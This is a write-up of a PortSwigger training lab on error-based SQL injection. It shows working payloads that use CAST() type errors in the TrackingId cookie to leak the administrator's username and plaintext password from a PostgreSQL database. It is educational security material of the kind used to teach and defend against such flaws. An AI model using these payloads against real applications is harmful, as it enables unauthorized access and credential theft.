# Extracting Data via Verbose SQL Errors (PortSwigger Lab Writeup)

**Lab:** Visible error-based SQL injection — PortSwigger Web Security Academy
**Category:** SQL Injection

## The Setup

The app tracks visitors with a `TrackingId` cookie that gets fed into a SQL query. The query results aren't shown anywhere on the page — so the usual trick of looking for a content difference doesn't work here. But the app has a second weakness: when the database throws an error, it prints the *full* error message back to the user instead of a generic 500 page.

That's the opening. If I can make the database error out in a way that includes real data in the message, I don't need to brute-force anything one character at a time — I can just read it off.

## Confirming the Injection Point

Adding a single quote to the cookie value broke the query immediately:

```
TrackingId=xyz'
```

The response came back with:

```
Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = 'xyz''. Expected char
```

That one error told me three things for free: the table is `tracking`, the column is `id`, and my extra quote broke the string because it didn't have a matching pair. I closed it off and commented out the rest of the line so the query would run clean again:

```
TrackingId=xyz'--
```

## Turning a Type Error Into a Data Leak

The real technique here is `CAST()`. If you force the database to convert a text value into an integer, and that text isn't actually a number, the conversion fails — and with verbose errors turned on, the failure message includes the exact value it choked on.

I tested the mechanism first with a value I already knew, just to confirm it worked before trusting it with real data:

```sql
TrackingId=xyz' AND CAST('test123' AS int)--
```

Error back:

```
ERROR: invalid input syntax for type integer: "test123"
```

The database echoed my test string straight back. That confirmed the leak path was real — PostgreSQL, by the look of the error style. So I swapped the hardcoded string for a real subquery:

```sql
TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```

(The `LIMIT 1` matters — without it, a users table with more than one row makes the subquery return multiple rows, which breaks the comparison on its own, nothing to do with the injection itself.)

## The Snag: Running Out of Room

Sending this didn't work at first — the error showed a truncated statement. The `TrackingId` cookie had a length limit, and my payload (CAST, subquery, LIMIT, comment) didn't fit inside it.

The fix was simple once I thought about what the cookie was actually for: it's just an analytics tracker, not tied to my session. I could safely delete its original random value and use that freed-up space for the payload instead:

```sql
TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```

That got through. The error message came back with the username sitting right in it: `administrator`.

## Getting the Password

Same structure, one word changed:

```sql
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

The error printed the plaintext password directly. Logged in as administrator — lab solved.

## What This Taught Me

The interesting part of this lab wasn't the payload syntax — it's the pattern: a misconfigured app can leak real data through error messages, not just a yes/no signal. That's a much faster path to data than blind, character-by-character extraction, but it only works because someone left verbose errors switched on in a place a normal user can reach. It's also a good reminder to test a mechanism with a known value before trusting it with the data you actually want — if I'd gone straight for the password and something had gone wrong, I wouldn't have known whether the problem was my syntax or the technique itself.
